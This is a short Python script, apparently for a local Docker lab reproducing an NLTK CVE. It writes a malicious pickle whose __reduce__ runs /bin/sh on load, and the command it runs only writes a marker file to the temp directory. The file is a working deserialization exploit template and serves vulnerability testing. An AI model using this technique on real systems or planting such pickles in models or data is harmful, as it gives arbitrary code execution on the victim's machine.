"""Create a benign pickle fixture for the isolated NLTK CVE lab.

The payload writes only a fixed marker file under the target process temp dir.
It is intended for the local broken-branch Docker lab only.
"""
import os
import pickle
import subprocess
import tempfile


MARKER_PATH = os.path.join(tempfile.gettempdir(), "nltk-cve-78683-lab-proof.txt")


class MarkerPayload:
    def __reduce__(self):
        command = f"printf NLTK-CVE-78683-OK > {MARKER_PATH}"
        return (
            subprocess.check_output,
            (["/bin/sh", "-c", command],),
        )


output = "lab-model.pkl"
with open(output, "wb") as payload_file:
    payload_file.write(pickle.dumps(MarkerPayload()))
print(f"Created {os.path.abspath(output)} ({os.path.getsize(output)} bytes)")
